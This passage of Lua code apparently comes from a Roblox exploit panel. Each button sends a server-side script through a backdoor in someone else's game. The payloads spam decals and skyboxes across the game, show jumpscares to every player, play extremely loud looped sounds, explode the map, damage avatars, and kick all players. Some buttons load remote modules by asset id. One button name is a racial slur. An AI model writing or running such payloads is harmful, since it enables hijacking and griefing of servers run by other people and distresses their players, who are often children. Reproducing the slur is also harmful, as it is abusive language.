        explosion.BlastRadius = 10
        explosion.BlastPressure = 500
        explosion.Parent = workspace
    end
end
local skyId = "rbxassetid://87228378014029"
local sky = Instance.new("Sky")
sky.Parent = game:GetService("Lighting")
sky.SkyboxBk = skyId
sky.SkyboxDn = skyId
sky.SkyboxFt = skyId
sky.SkyboxLf = skyId
sky.SkyboxRt = skyId
sky.SkyboxUp = skyId
local RunService = game:GetService("RunService")
RunService.Heartbeat:Connect(function(dt)
    local c = sky.SkyboxOrientation
    sky.SkyboxOrientation = Vector3.new(
        (c.X + 0 * dt) % 360,
        (c.Y + 0 * dt) % 360,
        (c.Z + -20 * dt) % 360
    )
end)
local de = "rbxassetid://87228378014029"
function exPro(root)
			for _, v in pairs(root:GetChildren()) do
				if v:IsA("Decal") and v.Texture ~= de then
					v.Parent = nil
				elseif v:IsA("BasePart") then
					local One = Instance.new("Decal", v)
					local Two = Instance.new("Decal", v)
					local Three = Instance.new("Decal", v)
					local Four = Instance.new("Decal", v)
					local Five = Instance.new("Decal", v)
					local Six = Instance.new("Decal", v)
					One.Texture = de
					Two.Texture = de
					Three.Texture = de
					Four.Texture = de
					Five.Texture = de
					Six.Texture = de
					One.Face = "Front"
					Two.Face = "Back"
					Three.Face = "Right"
					Four.Face = "Left"
					Five.Face = "Top"
					Six.Face = "Bottom"
				end
				exPro(v)
			end
end

function asdf(root)
			for _, v in pairs(root:GetChildren()) do
				asdf(v)
			end
end

		exPro(game.Workspace)
		asdf(game.Workspace)

local TextureId = "rbxassetid://87228378014029"
for _, obj in pairs(workspace:GetDescendants()) do
    if obj:IsA("BasePart") then
        if obj:FindFirstChild("@g00byd0lan:1993682643") then
            obj.GlobalParticle:Destroy()
        end
        local particle = Instance.new("ParticleEmitter")
        particle.Name = "@g00byd0lan:1993682643"
        particle.Texture = TextureId
        particle.Rate = 5
        particle.Lifetime = NumberRange.new(1.5, 3)
        particle.Speed = NumberRange.new(0.5, 1.5)
        particle.Size = NumberSequence.new(0.8)
        particle.Transparency = NumberSequence.new(0.2)
        particle.SpreadAngle = Vector2.new(360, 360)
        particle.Rotation = NumberRange.new(0, 360)
        particle.RotSpeed = NumberRange.new(-90, 90)
        particle.LightInfluence = 0
        particle.Brightness = 2
        particle.ZOffset = 1
        particle.Parent = obj
    end
end

sound4.Ended:Connect(function() 
local Id = "rbxassetid://87228378014029"
local Lighting = game:GetService("Lighting")
for _, obj in pairs(game:GetDescendants()) do
    if obj:IsA("Decal") and obj.Texture == Id then
        obj:Destroy()
    end
end
for _, sky in pairs(Lighting:GetChildren()) do
    if sky:IsA("Sky") then
        if sky.SkyboxBk == Id
        or sky.SkyboxDn == Id
        or sky.SkyboxFt == Id
        or sky.SkyboxLf == Id
        or sky.SkyboxRt == Id
        or sky.SkyboxUp == Id then
            sky:Destroy()
        end
    end
end
fold:Destroy() 
for _, obj in pairs(workspace:GetDescendants()) do
    if obj:IsA("ParticleEmitter") and obj.Name == "@g00byd0lan:1993682643" then
        obj:Destroy()
    end
end
end)
]]
runRemote(backdoor, codeText) 
end)

bf('anime girl sky', function()
local codeText = [[
--New script, My Discord Server: https://discord.gg/FT25Jt3 New script when we reach the 10 members
--Remake from sadrc7
--Anime Skin 
--MADE BY GAVIN(im made this in 30 minutes lol)

local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")

local function ProCoughShake(guiObject, duration, intensity)
	local originalPos = guiObject.Position
	local startTime = tick()
	local connection
	connection = RunService.Heartbeat:Connect(function()
		local t = tick() - startTime
		if t >= duration then
			guiObject.Position = originalPos
			connection:Disconnect()
			return
		end
		local shakeX = math.random(-intensity, intensity)
		local shakeY = math.random(-intensity, intensity)
		local sway = math.sin(t * 25) * (intensity * 0.8)
		guiObject.Position = originalPos + UDim2.new(0, shakeX + sway, 0, shakeY)
	end)
end

local function ZoomRotate(guiObject, zoomScale, time)
	local tween = TweenService:Create(
		guiObject,
		TweenInfo.new(time, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
		{
			Size = UDim2.new(
				guiObject.Size.X.Scale * zoomScale,
				guiObject.Size.X.Offset * zoomScale,
				guiObject.Size.Y.Scale * zoomScale,
				guiObject.Size.Y.Offset * zoomScale
			),
			Rotation = math.random(-5,5)
		}
	)
	tween:Play()
end

local function KasihJumpscare(v)
	if v:FindFirstChild("PlayerGui") and not v.PlayerGui:FindFirstChild("Screamer") then
		task.spawn(function()
			local newgui = Instance.new("ScreenGui")
			newgui.Name = "Screamer"
			newgui.IgnoreGuiInset = true
			newgui.ResetOnSpawn = false
			newgui.DisplayOrder = 10000
			newgui.Parent = v.PlayerGui
			local frame = Instance.new("Frame")
			frame.Parent = newgui
			frame.BackgroundColor3 = Color3.fromRGB(255,255,255)
			frame.Size = UDim2.new(1, 0, 1, 0)
			local newimage = Instance.new("ImageLabel")
			newimage.Parent = newgui
			newimage.Size = UDim2.new(0.95, 0, 0.93, 0)
			newimage.Position = UDim2.new(0.025, 0, 0.035, 0)
			newimage.BackgroundTransparency = 0
			newimage.BorderSizePixel = 0
			newimage.ScaleType = Enum.ScaleType.Stretch
			newimage.Image = "rbxassetid://119158248244319"
			local sou = Instance.new("Sound")
			sou.SoundId = "rbxassetid://82719020266339"
			sou.Volume = 10
			sou.Looped = false
			sou.Parent = newgui
			sou:Play()
			ProCoughShake(newimage, 0.6, 2)
			ZoomRotate(newimage, 1.02, 0.3)
			wait(2.342)
			ProCoughShake(newimage, 0.9, 6)
			ZoomRotate(newimage, 1.05, 0.25)
			newimage.Image = "rbxassetid://4344982548"
			ProCoughShake(newimage, 0.8, 5)
			ZoomRotate(newimage, 1.08, 0.25)
			sou.Ended:Connect(function() 
				newgui:Destroy()
			end)
		end)
	end
end

game.Players.PlayerAdded:Connect(function(v)
	v:WaitForChild("PlayerGui")
	KasihJumpscare(v)
end)

for _, v in pairs(game.Players:GetPlayers()) do
	KasihJumpscare(v)
end

wait(3.842)
local ss = Instance.new("Sound")
ss.Parent = game:GetService("Workspace")
ss.SoundId = "rbxassetid://134884767490882"
ss.Playing = true
ss.Looped = true
ss.Volume = 25
local s = Instance.new("Sky")
s.Parent = game:GetService("Lighting")
s.Name = "script by gavin"

while true do
	s.SkyboxBk = "http://www.roblox.com/asset/?id=21076888"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=21076888"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=21076888"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=21076888"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=21076888"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=21076888"
	wait(0.1)
	s.SkyboxBk = "http://www.roblox.com/asset/?id=21076945"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=21076945"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=21076945"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=21076945"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=21076945"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=21076945"
	wait(0.1)
	s.SkyboxBk = "http://www.roblox.com/asset/?id=21077007"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=21077007"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=21077007"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=21077007"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=21077007"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=21077007"
	wait(0.1)
	s.SkyboxBk = "http://www.roblox.com/asset/?id=21077125"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=21077125"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=21077125"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=21077125"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=21077125"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=21077125"
	wait(0.1)
	s.SkyboxBk = "http://www.roblox.com/asset/?id=21077227"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=21077227"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=21077227"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=21077227"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=21077227"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=21077227"
	wait(0.1)
	s.SkyboxBk = "http://www.roblox.com/asset/?id=21077345"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=21077345"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=21077345"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=21077345"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=21077345"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=21077345"
	wait(0.1)
end
]]
runRemote(backdoor, codeText) 
end)

bf('script nuke server', function()
local codeText = [[
local Players = game:GetService("Players")
local player = Players:FindFirstChild("]] .. PLAYER_NAME .. [[")

if player then
    local guide = player:WaitForChild("PlayerGui")
    local ScreenGui = Instance.new("ScreenGui")
    local Frame = Instance.new("Frame")
    local TextLabel = Instance.new("TextLabel")
    local TextButton = Instance.new("TextButton")
     
    ScreenGui.Name = "NukeGui"
    ScreenGui.Parent = guide
    ScreenGui.ResetOnSpawn = false
     
    Frame.Parent = ScreenGui
    Frame.BackgroundColor3 = Color3.fromRGB(27, 27, 27)
    Frame.Position = UDim2.new(0.5, -187, 0.5, -78)
    Frame.Size = UDim2.new(0, 375, 0, 157)
    Frame.Active = true 
    Frame.Draggable = true
     
    TextLabel.Parent = Frame
    TextLabel.BackgroundColor3 = Color3.fromRGB(71, 71, 71)
    TextLabel.Size = UDim2.new(0, 375, 0, 50)
    TextLabel.Font = Enum.Font.GothamBold
    TextLabel.Text = "NUKE SERVER GUI (REMAKE)"
    TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
    TextLabel.TextSize = 14.000
     
    TextButton.Parent = Frame
    TextButton.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
    TextButton.Position = UDim2.new(0.232, 0, 0.471, 0)
    TextButton.Size = UDim2.new(0, 200, 0, 50)
    TextButton.Font = Enum.Font.GothamBold
    TextButton.Text = "NUKE"
    TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
    TextButton.TextSize = 18.000

    TextButton.MouseButton1Click:Connect(function()
    local Players = game:GetService("Players")

   local function KickAll()
	local gameId = game.GameId
	local jobId = game.JobId

	local errorBlock = 
		"setmeable.Function table 00x00010001010\n" ..
		"error: replication denied\n" ..
		"internal flag: 0xA01F\n\n"

	for _, plr in ipairs(Players:GetPlayers()) do
		pcall(function()
			plr:Kick(
				errorBlock ..
				"GameId: " .. tostring(gameId) .. "\n" ..
				"JobId: " .. tostring(jobId)
			)
		end)
	end
end

        local Model = Instance.new("Model", workspace)
        local Cloud1 = Instance.new("Part")
        local Cloud2 = Instance.new("Part")
        local Cloud1Mesh = Instance.new("SpecialMesh")
        local Cloud2Mesh = Instance.new("SpecialMesh")
        local Sound = Instance.new("Sound", workspace)
        local sky = Instance.new("Sky")
        
        local NUKE_COLOR = 24
        local CLOUD_TRANSPARENCY = 0.25

        local function radiation(hit)
            local h = hit.Parent:FindFirstChild("Humanoid")
            if h then
                h.WalkSpeed = 5
                pcall(function() hit.Parent["Right Leg"]:Destroy() end)
                pcall(function() hit.Parent["Left Arm"]:Destroy() end)
                task.spawn(function()
                    for i = 1, 100 do
                        h.Health = h.Health - 10
                        task.wait(1)
                    end
                end)
            end
        end

        local function unanchor(m)
            for _, i in pairs(m:GetDescendants()) do
                if i:IsA("BasePart") then
                    i.Anchored = false
                    i.Material = Enum.Material.CorrodedMetal
                    i.BrickColor = BrickColor.new(26)
                    local Fire = Instance.new("Fire", i)
                    Fire.Size = math.random(5, 10)
                    i:BreakJoints()
                    i.Touched:Connect(radiation)
                end
            end
        end

        unanchor(workspace)

        Sound.SoundId = "rbxassetid://2248511"
        Sound.PlaybackSpeed = 0.2
        Sound.Volume = 10
        Sound:Play()

        Model.Name = "Mushroom Cloud"
        
        Cloud1.Parent = Model
        Cloud1.Anchored = true
        Cloud1.CanCollide = false
        Cloud1Mesh.Parent = Cloud1
        Cloud1Mesh.MeshType = Enum.MeshType.FileMesh
        Cloud1Mesh.MeshId = "rbxassetid://1095708"
        Cloud1Mesh.Scale = Vector3.new(95, 300, 195)
        
        Cloud2.Parent = Model
        Cloud2.Anchored = true
        Cloud2.CanCollide = false
        Cloud2.Position = Cloud2.Position + Vector3.new(0, 587, 0)
        Cloud2Mesh.Parent = Cloud2
        Cloud2Mesh.MeshType = Enum.MeshType.FileMesh
        Cloud2Mesh.MeshId = "rbxassetid://1095708"
        Cloud2Mesh.Scale = Vector3.new(399, 399, 649)
        
        Cloud1.Transparency = CLOUD_TRANSPARENCY
        Cloud2.Transparency = CLOUD_TRANSPARENCY
        Cloud1.BrickColor = BrickColor.new(NUKE_COLOR)
        Cloud2.BrickColor = BrickColor.new(NUKE_COLOR)

        sky.Parent = game.Lighting
        sky.SkyboxBk = "rbxassetid://1012890"
        sky.SkyboxDn = "rbxassetid://1012891"
        sky.SkyboxFt = "rbxassetid://1012887"
        sky.SkyboxLf = "rbxassetid://1012889"
        sky.SkyboxRt = "rbxassetid://1012888"
        sky.SkyboxUp = "rbxassetid://1014449"

        local explosion = Instance.new("Explosion")
        explosion.Parent = workspace
        explosion.BlastRadius = 999999
        explosion.BlastPressure = 1000000
        
        game.Lighting.Brightness = 999
        game.Lighting.OutdoorAmbient = Color3.new(1, 0, 0)

         task.delay(54, function()
         	KickAll()
         end)
        task.spawn(function()
            for i = 1, 8 do
                Cloud1Mesh.Scale = Cloud1Mesh.Scale + Vector3.new(0, 200, 0)
                task.wait(0.25)
            end
        end)
    end)
end
]]
runRemote(backdoor, codeText)

end)

bf('Hacked By vengium', function()
local codeText = [[
local Nyan = Instance.new("Sound")
Nyan.Parent = game.SoundService
Nyan.Looped = true
Nyan.SoundId = "rbxassetid://1840712882"
Nyan.Pitch = 1
Nyan.Volume = 10
Nyan:Play()

local sky = Instance.new("Sky")
sky.CelestialBodiesShown = false
sky.SkyboxUp = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxBk = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=138793192659505"
sky.Parent = game.Lighting

local ID =18889618673 --id here
function spamDecal(v)
	if v:IsA("Part") then
		for i=0, 5 do
			D = Instance.new("Decal")
			D.Name = "MYDECALHUE"
			D.Face = i
			D.Parent = v
			D.Texture = ("http://www.roblox.com/asset/?id="..Id)
		end
	else
		if v:IsA("Model") then
			for a,b in pairs(v:GetChildren()) do
				spamDecal(b)
			end
		end
	end
end
function decalspam(id) --use this function, not the one on top
	Id = id
	for i,v in pairs(game.Workspace:GetChildren()) do
		if v:IsA("Part") then
		for i=0, 5 do
			D = Instance.new("Decal")
			D.Name = "MYDECALHUE"
			D.Face = i
			D.Parent = v
			D.Texture = ("http://www.roblox.com/asset/?id="..id)
		end
	else
		if v:IsA("Model") then
			for a,b in pairs(v:GetChildren()) do
				spamDecal(b)
			end
		end
	end
end
end

decalspam(ID)
]]
runRemote(backdoor, codeText) 
end)

bf('Audio Visualiser', function()
local codeText = [[
-- Audio Visualizer
require(127092129869697):load("]] .. PLAYER_NAME .. [[",95245136142405,13,0.1)
]]
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Evil Faave Jumpscare', function() 
local codeText = [[
-- Made by gavinrgb27 








local Players = game:GetService("Players")
for _, player in ipairs(Players:GetPlayers()) do 
local GUI = Instance.new("ScreenGui")
GUI.Name = "pop"
GUI.Parent = player:WaitForChild("PlayerGui")
GUI.IgnoreGuiInset = true
GUI.Enabled = false
local v2 = Instance.new("ViewportFrame")
v2.Size = UDim2.new(1, 0, 1, 0)
v2.BackgroundTransparency = 1
v2.ZIndex = 3
local ffame = Instance.new("Frame",GUI)
ffame.Size = UDim2.new(1,0,1,0)
ffame.BackgroundColor3 = Color3.fromRGB(0,0,0)
v2.Parent = GUI
local v_u_3 = Instance.new("Camera")
v_u_3.Parent = v2
v_u_3.FieldOfView = 111
v2.CurrentCamera = v_u_3
local world = Instance.new("WorldModel")
world.Parent = v2
local v_u_4 = Instance.new("Model")
v_u_4.Name = "boi"
v_u_4.Parent = world
local v_u_11 = Instance.new('Part')
v_u_11.Name = 'Head'
v_u_11.Parent = v_u_4
v_u_11.Size = Vector3.new(5,5,5)
--v_u_11.CFrame = CFrame.new(128.50428771972656,4.613368511199951,45.980003356933594,-4.371138828673793e-08,0,-1,0,1,0,1,0,-4.371138828673793e-08)
v_u_11.Rotation = Vector3.new(-4.6,-90,0)
v_u_11.Color = Color3.new(0.06666667014360428,0.06666667014360428,0.06666667014360428)
v_u_11.Material = Enum.Material.Glass
v_u_11.Reflectance = 0
v_u_11.Transparency = 0
v_u_11.Anchored = true
v_u_11.CanCollide = true
v_u_11.CanTouch = true
v_u_11.CanQuery = true
v_u_11.CastShadow = true
v_u_11.Massless = false
local v3_Decal = Instance.new('Decal')
v3_Decal.Name = 'Decal'
v3_Decal.Parent = v_u_11
v3_Decal.Texture = 'rbxassetid://8485799110'
v3_Decal.Transparency = 0
v3_Decal.Face = Enum.NormalId.Right

v_u_3.CFrame = CFrame.new(Vector3.new(0,0,2), v_u_11.Position)
    GUI.Enabled = true
    local v9 = Instance.new("ScreenGui")
    v9.Parent = player:WaitForChild("PlayerGui")
    local v10 = Instance.new("Sound")
    v10.Parent = v9
    v10.Volume = 3
    v10.SoundId = "rbxassetid://1839870917"
    v10:Play()

    local v12 = game:GetService("RunService")
    local v_u_13 = 0.05
    
    local v18 = v12.Heartbeat:Connect(function(dt)
        if v_u_11 then
            v_u_13 = v_u_13 + (0.3 - v_u_13) * 0.09 * dt
            
            local base = CFrame.new(v_u_11.Position + Vector3.new(0, 0.5, 4), v_u_11.Position)
            
            local shakeX = math.random(-v_u_13 * 100, v_u_13 * 100) / 100
            local shakeY = math.random(-v_u_13 * 100, v_u_13 * 100) / 100
            
            v_u_3.CFrame = base + Vector3.new(shakeX, shakeY, 0)
        end
    end)
    task.wait(10)
    if v18 then
        v18:Disconnect()
    end
    v10:Stop()
    v10.SoundId = "rbxassetid://6270627739"
    v10.Volume = 3
    v10.PlaybackSpeed = 0.7
    v10:Play()
    task.wait(4)
    GUI:Destroy()
    v9:Destroy()
    v_u_5 = false
end

]]
KK.Text = codeText
runRemote(backdoor, codeText) 
end)
-- devoyance v4 idzz
bf('Devoyance V4 idzz', function() 
local codeText = 'require(74508048094568)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)

bf('Cladre Wrath Skybox', function() 
local codeText = [[
local voc = "rbxthumb://type=Asset&id=77473950489082&w=420&h=420"
local sky = Instance.new("Sky")
sky.Name = "HdAdminSkybox"
sky.CelestialBodiesShown = false
sky.SkyboxUp = voc
sky.SkyboxBk = voc
sky.SkyboxDn = voc ----"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxRt = voc ---"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxLf = voc -------"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxFt = voc --------"http://www.roblox.com/asset/?id=138793192659505"
sky.Parent = game:GetService("Lighting")
]]
runRemote(backdoor, codeText) 
end)

bf('Karl Kuehberger Skybox', function() 
local codeText = [[
local voc = "rbxthumb://type=Asset&id=122533961364472&w=420&h=420"
local sky = Instance.new("Sky")
sky.CelestialBodiesShown = false
sky.SkyboxUp = voc
sky.SkyboxBk = voc
sky.SkyboxDn = voc ----"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxRt = voc ---"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxLf = voc -------"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxFt = voc --------"http://www.roblox.com/asset/?id=138793192659505"
sky.Parent = game:GetService("Lighting")
local s4=Instance.new("Sound")
s4.Name="HdAdminSound"
s4.Parent=game.Workspace
s4.SoundId="rbxassetid://1842227851"
s4.Volume=67
s4.PlaybackSpeed=1.2345
s4.Looped=true
s4:Play()
]]
runRemote(backdoor, codeText) 
end)

bf('Do flop skybox', function() 
local codeText = [[
local k5={
1764379009,
1764379549,
1764380028,
1764381041,
1764381537,
1764381961,
1764383304,
1764453609,
1764452787,
1764386443
}

local sky = Instance.new("Sky")
sky.CelestialBodiesShown = false
sky.SkyboxUp = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxBk = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxDn = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxRt = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxLf = "http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxFt = "http://www.roblox.com/asset/?id=138793192659505"
local s4=Instance.new("Sound")
s4.Name="HdAdminSound"
s4.Parent=game.Workspace
s4.SoundId="rbxassetid://96020582428789"
s4.Volume=100000
s4.PlaybackSpeed=0.36800000071525574
s4.Looped=true
s4:Play()
task.spawn(function()
	while true do
		for _,c2 in ipairs(k5) do
			sky.SkyboxUp="http://www.roblox.com/asset/?id=" .. c2
			--task.wait(.1)
         sky.SkyboxBk="http://www.roblox.com/asset/?id=" .. c2
			--task.wait(.1)
         sky.SkyboxDn="http://www.roblox.com/asset/?id=" .. c2
			--task.wait(.1)
         sky.SkyboxRt="http://www.roblox.com/asset/?id=" .. c2
			--task.wait(.1)
         sky.SkyboxLf="http://www.roblox.com/asset/?id=" .. c2
			--task.wait(.1)
         sky.SkyboxFt="http://www.roblox.com/asset/?id=" .. c2
			task.wait(.1)
		end
	end
end)

sky.Parent = game:GetService("Lighting")

]]
runRemote(backdoor, codeText) 
end)

bf('HaxxorIfy destroy', function() 
local codeText = [[
local mus = "rbxassetid://85405565083908"
local s4=Instance.new("Sound")
s4.Name="HdAdminSound"
s4.Parent=game.ReplicatedStorage
s4.SoundId=mus
s4.Volume=5
s4.PlaybackSpeed=1
s4.Looped=true
s4:Play()
--
s4.Parent=game:GetService("ReplicatedStorage")
local sky = Instance.new("Sky")
sky.CelestialBodiesShown = false
sky.Name = "HdAdminSkybox"
local IDF = "rbxthumb://type=Asset&id=91233017466841&w=420&h=420"
sky.SkyboxUp = IDF
sky.SkyboxBk = IDF---"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxDn = IDF---"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxRt = IDF---"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxLf = IDF---"http://www.roblox.com/asset/?id=138793192659505"
sky.SkyboxFt = IDF---"http://www.roblox.com/asset/?id=138793192659505"
sky.Parent = game:GetService("Lighting")
function exPro(root)
			for _, v in pairs(root:GetChildren()) do
			-----	if v:IsA("Decal") and v.Texture ~= IDF then
				-----	v.Parent = nil
				if v:IsA("BasePart") then
					---v.Material = "Plastic"
					v.Transparency = 0
					local One = Instance.new("Decal", v)
					local Two = Instance.new("Decal", v)
					local Three = Instance.new("Decal", v)
					local Four = Instance.new("Decal", v)
					local Five = Instance.new("Decal", v)
					local Six = Instance.new("Decal", v)
					One.Texture = IDF---
					Two.Texture = IDF---
					Three.Texture = IDF---
					Four.Texture = IDF---
					Five.Texture = IDF---
					Six.Texture = IDF---
					One.Face = "Front"
					Two.Face = "Back"
					Three.Face = "Right"
					Four.Face = "Left"
					Five.Face = "Top"
					Six.Face = "Bottom"
				end
				exPro(v)
			end
end
function asdf(root)
			for _, v in pairs(root:GetChildren()) do
				asdf(v)
			end
end
		exPro(game.Workspace)
		asdf(game.Workspace)

math.randomseed(tick() % 1 * 1e6)
noises = {'rbxassetid://230287740','rbxassetid://271787597','rbxassetid://153752123','rbxassetid://271787503'}
sound = coroutine.create(function()
	a = Instance.new("Sound",workspace)
	a.SoundId = "rbxassetid://141509625"
	a.Name = "HdAdminSound"
	a.Volume = 58359
	a.Looped = true
	a:Play()
	while wait(0.2) do
		rainin = workspace:FindFirstChild("RAINING MEN")
		if not rainin then
			a = Instance.new("Sound",workspace)
			a.SoundId = "rbxassetid://9007859985"
			a.Name = "HdAdminSound"
			a.Volume = 58359
			a.Looped = true
			a:Play()
		end
	end
end)

rain = coroutine.create(function()
	while wait(10 % 1 * 1e2) do
		part = Instance.new("Part",workspace)
		part.Name = "HdAdminMeshes"
		mesh = Instance.new("SpecialMesh",part)
		sound = Instance.new("Sound",workspace)
		part.CanCollide = false
		part.Size = Vector3.new(440,530,380)
		part.Position = Vector3.new(math.random(-3000,1000),math.random(1,3000),math.random(-3000,3000))
		sound.SoundId = noises[math.random(1,#noises)]
		sound:Play()
		sound.Ended:connect(function()
			sound:Destroy()
		end)
		mesh.MeshType = "FileMesh"
		mesh.MeshId = "rbxassetid://7234998844"
		mesh.TextureId = IDF
	end
end)
coroutine.resume(sound)
coroutine.resume(rain)
        local Model = Instance.new("Model", workspace)
        local Cloud1 = Instance.new("Part")
        local Cloud2 = Instance.new("Part")
        local Cloud1Mesh = Instance.new("SpecialMesh")
        local Cloud2Mesh = Instance.new("SpecialMesh")
        local Sound = Instance.new("Sound", workspace)
        local NUKE_COLOR = 24
        local CLOUD_TRANSPARENCY = 0.25
        local function radiation(hit)
            local h = hit.Parent:FindFirstChild("Humanoid")
            if h then
                h.WalkSpeed = 5
                pcall(function() hit.Parent["Right Leg"]:Destroy() end)
                pcall(function() hit.Parent["Left Arm"]:Destroy() end)
                task.spawn(function()
                    for i = 1, 100 do
                        h.Health = h.Health - 10
                        task.wait(1)
                    end
                end)
            end
        end
        local function unanchor(m)
            for _, i in pairs(m:GetDescendants()) do
                if i:IsA("BasePart") then
                    i.Anchored = false
                    ----i.Material = Enum.Material.CorrodedMetal
                    ----i.BrickColor = BrickColor.new(26)
                    local Fire = Instance.new("Fire", i)
                    Fire.Size = math.random(5, 10)
                    i:BreakJoints()
                    i.Touched:Connect(radiation)
                end
            end
        end

        unanchor(workspace)
        Sound.SoundId = "rbxassetid://2248511"
        Sound.PlaybackSpeed = 0.25
        Sound.Volume = 10
        Sound:Play()
        Model.Name = "Mushroom Cloud"
        Cloud1.Parent = Model
        Cloud1.Anchored = true
        Cloud1.CanCollide = false
        Cloud1Mesh.Parent = Cloud1
        Cloud1Mesh.MeshType = Enum.MeshType.FileMesh
        Cloud1Mesh.MeshId = "rbxassetid://1095708"
        Cloud1Mesh.Scale = Vector3.new(95, 300, 195)
        Cloud2.Parent = Model
        Cloud2.Anchored = true
        Cloud2.CanCollide = false
        Cloud2.Position = Cloud2.Position + Vector3.new(0, 587, 0)
        Cloud2Mesh.Parent = Cloud2
        Cloud2Mesh.MeshType = Enum.MeshType.FileMesh
        Cloud2Mesh.MeshId = "rbxassetid://1095708"
        Cloud2Mesh.Scale = Vector3.new(399, 399, 649)
        Cloud1.Transparency = CLOUD_TRANSPARENCY
        Cloud2.Transparency = CLOUD_TRANSPARENCY
        Cloud1.BrickColor = BrickColor.new(NUKE_COLOR)
        Cloud2.BrickColor = BrickColor.new(NUKE_COLOR)
        local explosion = Instance.new("Explosion")
        explosion.Parent = workspace
        explosion.BlastRadius = 999999
        explosion.BlastPressure = 1000000
        game.Lighting.Brightness = 999
        game.Lighting.OutdoorAmbient = Color3.new(1, 0, 0)
        task.spawn(function()
            for i = 1, 8 do
                Cloud1Mesh.Scale = Cloud1Mesh.Scale + Vector3.new(0, 200, 0)
                task.wait(0.25)
            end
        end)
wait(9.6)
for _,hitler in ipairs(game:GetService'Players':GetPlayers()) do
local huh = [=[
??????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????????
]=]       
		hitler:Kick(huh)
end
]]
runRemote(backdoor, codeText) 
end)

bf('Nigger Theme', function() 
local codeText = [[
local s4=Instance.new("Sound")
s4.Name="HdAdminSound"
s4.Parent=game:GetService'ReplicatedStorage'
s4.SoundId="rbxassetid://135787570731618"-----117048618540022"
s4.Volume=1000
s4.PlaybackSpeed=3.5----9
s4.Looped=true
s4:Play()
]]
runRemote(backdoor, codeText) 
end)
